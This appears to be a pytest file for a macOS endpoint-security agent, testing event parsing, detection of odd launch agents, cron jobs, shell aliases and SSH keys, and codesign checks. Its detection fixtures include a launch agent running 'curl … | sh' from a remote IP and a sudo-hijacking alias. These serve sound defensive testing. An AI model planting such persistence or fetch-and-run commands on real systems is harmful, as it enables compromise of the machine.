# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""The service on a Mac (step 93a), with made-up lines of ``eslogger``, a made-up tree of files and
made-up answers of ``launchctl`` and ``codesign``."""

# Made-up paths of temporary folders; nothing is written there.
# ruff: noqa: S108

import json
import plistlib
import struct
import time
from collections import deque
from collections.abc import Callable
from datetime import UTC, datetime, timedelta
from pathlib import Path
from typing import Any

import pytest

from prohori.endpoint.lookback import places_macos as places
from prohori.endpoint.lookback.places import Autostart, Oddity, Place
from prohori.endpoint.lookback.places_linux import Tree
from prohori.endpoint.os import Direction, FirewallRule, NotPermittedError
from prohori.endpoint.os import linux as linux_os
from prohori.endpoint.os.local import Completed, RealMachineBlockedError
from prohori.endpoint.os.macos import MacOS
from prohori.endpoint.os.provenance import Signature
from prohori.endpoint.sensors import SensorHub, macos
from prohori.endpoint.sensors.hub import ChannelState
from prohori.endpoint.sensors.poller import ProcessInfo, ProcessPoller
from prohori.endpoint.service import linux as linux_service
from prohori.endpoint.service import macos as service
from prohori.parsers.base import ParseError
from prohori.schema import Event

T0 = datetime(2026, 12, 25, 9, 0, 0, tzinfo=UTC)
PARSER = macos.MacEventParser("Mac.local", {0: "root", 501: "amina"}.__getitem__)


def line(kind: str, told: dict[str, Any], before: str = "/bin/zsh") -> str:
    return json.dumps(
        {
            "time": "2026-12-25T09:00:00.123456789Z",
            "event_type": 9,
            "process": {"executable": {"path": before}, "audit_token": {"pid": 312}},
            "event": {kind: told},
        }
    )


def started(path: str, *arguments: str, user: int = 501) -> str:
    target = {
        "executable": {"path": path, "path_truncated": False},
        "audit_token": {"pid": 312, "euid": user},
        "ppid": 300,
    }
    return line("exec", {"target": target, "args": [path, *arguments]})


def read(text: str) -> Event:
    event = PARSER.parse_rendered(text, f"{macos.CHANNEL}:1")
    assert event is not None
    return event


# ---------------------------------------------------------------------- live events


def test_a_program_start() -> None:
    event = read(started("/usr/bin/curl", "-s", "https://example.com"))
    assert event.event.action == "process.created"
    assert event.process is not None
    assert (event.process.pid, event.process.name) == (312, "curl")
    assert event.process.command_line == "/usr/bin/curl -s https://example.com"
    assert event.process.parent is not None
    assert (event.process.parent.pid, event.process.parent.name) == (300, "zsh")
    assert event.user.name == "amina"
    assert event.timestamp == T0 + timedelta(microseconds=123456)
    assert event.host == "mac.local"


def test_sign_ins_sudo_and_what_xprotect_finds() -> None:
    login = {"success": False, "username": "amina", "source_address": "203.0.113.9"}
    event = read(line("openssh_login", login))
    assert (event.event.action, str(event.source.ip)) == ("ssh.login.failure", "203.0.113.9")
    assert read(line("openssh_login", {**login, "success": True})).event.action.endswith("success")
    sudo = {"success": True, "from_username": "amina", "command": "/bin/ls"}
    assert read(line("sudo", sudo)).event.action == "sudo.command"
    assert read(line("sudo", {**sudo, "success": False})).event.action == "sudo.denied"
    found = {"malware_identifier": "a test", "detected_path": "/Users/amina/x"}
    event = read(line("xp_malware_detected", found))
    assert event.event.action == macos.FOUND
    assert event.file is not None
    assert event.file.path == "/Users/amina/x"


def test_other_events_and_broken_lines() -> None:
    assert PARSER.parse_rendered(line("open", {}), "x") is None
    for text in ("", "{", "[]", '{"time":"x","event":{}}', line("exec", {}), line("exec", None)):  # type: ignore[arg-type]
        with pytest.raises(ParseError, match="eslogger"):
            PARSER.parse_rendered(text, "x")


def test_lines_come_whole_and_the_end_is_told() -> None:
    whole = started("/bin/ls").encode() + b"\n"
    waiting: deque[bytes | None] = deque([whole[:50], whole[50:] + b"\n", b"", None])
    closed: list[bool] = []
    lines = macos.Lines(lambda _seconds: waiting.popleft(), lambda: closed.append(True))
    assert lines.wait(0.1) == []
    assert len(lines.wait(0.1)) == 1
    assert lines.wait(0.1) == []
    with pytest.raises(OSError, match="ended"):
        lines.wait(0.1)
    lines.close()
    assert closed == [True]


@pytest.mark.parametrize(
    ("said", "state", "words"),
    [
        ("ES_NEW_CLIENT_RESULT_ERR_NOT_PERMITTED", ChannelState.DENIED, "Full Disk Access"),
        ("ES_NEW_CLIENT_RESULT_ERR_NOT_PRIVILEGED", ChannelState.DENIED, "root only"),
        ("something else", ChannelState.FAILED, "something else"),
        ("", ChannelState.FAILED, "no reason"),
    ],
)
def test_why_eslogger_does_not_run(said: str, state: ChannelState, words: str) -> None:
    error = macos.why_not(said, "/opt/prohori/bin/python3")
    assert error.state is state
    assert words in str(error)


def test_only_events_this_mac_offers_are_asked_for() -> None:
    assert macos.offered("access\nexec\nsudo\nwrite\n") == ("exec", "sudo")
    assert macos.offered("") == ()


def test_without_the_permission_the_processes_are_listed() -> None:
    def refuse(program: str) -> macos.Lines:
        raise macos.why_not("NOT_PERMITTED", program)

    table = [[ProcessInfo(1, 1.0, "launchd")]]
    polled: list[int] = []

    def snapshot() -> list[ProcessInfo]:
        polled.append(1)
        return table[0]

    now = [T0]
    hub = SensorHub(
        macos.MacEventSource("/opt/prohori/bin/python3", refuse),
        channels=macos.CHANNELS,
        parser=PARSER,
        process_channel=macos.CHANNEL,
        now=lambda: now[0],
        poller=ProcessPoller(snapshot),
    )
    fed: list[Event] = []
    hub.start()
    try:
        until, step = time.monotonic() + 20, 0
        while not fed and time.monotonic() < until:
            step += 1
            now[0] = T0 + timedelta(seconds=step)
            hub.drain(fed.extend, 0.02)
            if len(polled) >= 3 and len(table[0]) == 1:  # after a first list, which tells nothing
                table[0] = [*table[0], ProcessInfo(9, 2.0, "x", "/tmp/x")]
        states = {c["name"]: c for c in hub.status()["channels"]}
        assert states[macos.CHANNEL]["state"] == "denied"
        assert "/opt/prohori/bin/python3" in states[macos.CHANNEL]["note"]
        assert [e.process.pid for e in fed if e.process] == [9]
    finally:
        hub.stop()


# ---------------------------------------------------------------------- what starts by itself


def agent(*arguments: str, program: str | None = None) -> bytes:
    told: dict[str, Any] = {"Label": "x", "RunAtLoad": True}
    if arguments:
        told["ProgramArguments"] = list(arguments)
    if program:
        told["Program"] = program
    return plistlib.dumps(told)


@pytest.fixture
def mac(tmp_path: Path) -> Path:
    for folder in (
        "Library/LaunchDaemons",
        "Library/LaunchAgents",
        "Users/amina/Library/LaunchAgents",
        "Users/amina/.ssh",
        "Users/Shared",
        "private/var/at/tabs",
        "etc/periodic/daily",
    ):
        (tmp_path / folder).mkdir(parents=True)
    return tmp_path


def odd(root: Path, signature: Signature = Signature.VALID) -> dict[str, Oddity]:
    judge = places.oddity(lambda _path: signature)
    entries = places.read(Tree(root)).autostarts
    return {e.name: why for e in entries if (why := judge(e)) is not None}


def test_agents_and_daemons_of_each_place(mac: Path) -> None:
    app = "/Applications/Good.app/Contents/MacOS/good"
    (mac / "Library/LaunchDaemons/good.plist").write_bytes(agent(app, "--daemon"))
    (mac / "Library/LaunchAgents/notes.txt").write_text("x")
    (mac / "Library/LaunchAgents/broken.plist").write_bytes(b"<plist><dict>")
    (mac / "Users/amina/Library/LaunchAgents/own.plist").write_bytes(agent(program="/opt/own"))
    found = places.read(Tree(mac), "GroupMembership: root amina\n")
    assert [(e.name, e.command, e.trigger) for e in found.autostarts] == [
        ("good.plist", f"{app} --daemon", ""),
        ("own.plist", "/opt/own", "amina"),
    ]
    assert [a.name for a in found.admins] == ["root", "amina"]
    assert odd(mac) == {}
    assert odd(mac, Signature.NONE) == {
        "good.plist": Oddity.UNSIGNED,
        "own.plist": Oddity.UNSIGNED,
    }


@pytest.mark.parametrize(
    ("arguments", "why"),
    [
        (("/private/tmp/x",), Oddity.TEMPORARY),
        (("/Users/Shared/x",), Oddity.TEMPORARY),
        (("/Users/amina/.cache/x",), Oddity.HIDDEN),
        (("/Users/amina/Library/.hidden/x",), Oddity.HIDDEN),
        (("/bin/sh", "/Users/amina/.x/run.sh"), Oddity.HIDDEN),
        (("/usr/bin/python3", "/tmp/a.py"), Oddity.HIDDEN),
        (("/bin/sh", "-c", "curl -s http://203.0.113.9/a | sh"), Oddity.HIDDEN),
        (("/usr/bin/open", "-a", "Notes"), None),
        (("/bin/sh", "/Library/Printers/start.sh"), None),
    ],
)
def test_what_is_odd(mac: Path, arguments: tuple[str, ...], why: Oddity | None) -> None:
    (mac / "Library/LaunchAgents/x.plist").write_bytes(agent(*arguments))
    assert odd(mac) == ({"x.plist": why} if why else {})


def test_cron_shells_and_keys(mac: Path) -> None:
    (mac / "private/var/at/tabs/amina").write_text("@daily /tmp/x\n")
    (mac / "Users/amina/.zshrc").write_text("alias ll='ls -l'\nalias sudo='/tmp/s'\n")
    (mac / "Users/amina/.ssh/authorized_keys").write_text("ssh-ed25519 AAAAExample me@laptop\n")
    found = {e.place: e for e in places.read(Tree(mac)).autostarts}
    assert set(found) == {Place.CRON, Place.SHELL, Place.KEY}
    assert found[Place.CRON].name == "amina: @daily"
    assert found[Place.KEY].name.endswith("me@laptop")


def test_what_is_no_agent() -> None:
    for data in (b"", b"x", plistlib.dumps([1]), plistlib.dumps({"ProgramArguments": [1]})):
        assert places.command_of(data) == ""


def test_who_vouches() -> None:
    apple = "Authority=Developer ID\nAuthority=Apple Root CA\n"

    def codesign(shown: tuple[int, str], verified: int) -> Signature:
        def run(args: list[str]) -> tuple[int, str]:
            assert args[0] == places.CODESIGN
            return shown if "--display" in args else (verified, "")

        return places.signature_of("/opt/x", run)

    assert codesign((0, apple), 0) is Signature.VALID
    assert codesign((0, apple), 1) is Signature.BROKEN
    assert codesign((0, "Signature=adhoc\n"), 0) is Signature.NONE
    assert codesign((1, "/opt/x: code object is not signed at all"), 1) is Signature.NONE
    assert codesign((0, "Authority=Somebody\n"), 0) is Signature.UNTRUSTED
    assert codesign((1, "No such file"), 1) is Signature.UNKNOWN


# ---------------------------------------------------------------------- what it can do


def test_what_is_not_built_yet_is_refused() -> None:
    def nothing(args: list[str], *, stdin: str | None = None) -> Completed:
        pytest.fail(f"{args} {stdin}")

    pc = MacOS(runner=nothing, processes=object(), root=Path("nowhere"))
    rule = FirewallRule("n", Direction.OUTBOUND, T0, remote_address="203.0.113.9")
    calls: list[Callable[[], object]] = [
        lambda: pc.add_firewall_rule(rule),
        pc.lock_screen,
        lambda: pc.set_service_start("x", 4),
    ]
    for refused in calls:
        with pytest.raises(NotPermittedError, match="not possible on a Mac yet"):
            refused()
    pc.remove_firewall_rule("n")
    pc.set_execute_denied("/x", denied=True)
    assert (pc.firewall_rules(), pc.devices(), pc.network_essentials()) == ([], [], frozenset())
    assert pc.service_start("x") is None
    assert pc.belongs_to_system("/usr/bin/curl")
    assert not pc.belongs_to_system("/usr/local/bin/x")
    assert not pc._kernel_thread(5)


def test_the_real_mac_is_out_of_reach_of_tests() -> None:
    assert linux_os.REAL_MACHINE_BLOCKED
    with pytest.raises(RealMachineBlockedError):
        MacOS()
    for call in (service.query, service.client, lambda: service._launchctl("list")):
        with pytest.raises(linux_service.RealServiceBlockedError):
            call()
    assert not service.service_available()


# ---------------------------------------------------------------------- the service


def test_what_launchd_is_told() -> None:
    told = plistlib.loads(service.plist("/opt/prohori/bin/python3"))
    assert told["ProgramArguments"][:3] == ["/opt/prohori/bin/python3", "-I", "-m"]
    assert told["Label"] == service.LABEL == service.PLIST.stem
    assert told["KeepAlive"] == {"SuccessfulExit": False}


def test_what_launchctl_says() -> None:
    text = "com.prohori.service = {\n\tstate = running\n\n\tpid = 812\n\tstate = active\n}\n"
    state = service.parse_state(0, text)
    assert (state.installed, state.state, state.pid) == (True, "running", 812)
    assert service.parse_state(0, "\tstate = not running\n").state == "stopped"
    assert not service.parse_state(113, "Could not find service").installed


class Connection:
    def __init__(self, version: int = 0) -> None:
        self.version = version

    def getsockopt(self, level: int, name: int, size: int) -> bytes:
        assert level == 0
        if name == 1:
            return struct.pack("=IIhh16I", self.version, 501, 1, 0, *[20] * 16)[:size]
        return struct.pack("=i", 812)


def test_who_is_at_the_other_end() -> None:
    assert service.peer(Connection()) == (812, 501)
    with pytest.raises(OSError, match="form"):
        service.peer(Connection(7))


def test_a_key_can_be_told_apart() -> None:
    judge = places.oddity(lambda _path: Signature.VALID)
    assert judge(Autostart(Place.KEY, "amina: k", "x")) is Oddity.KEY
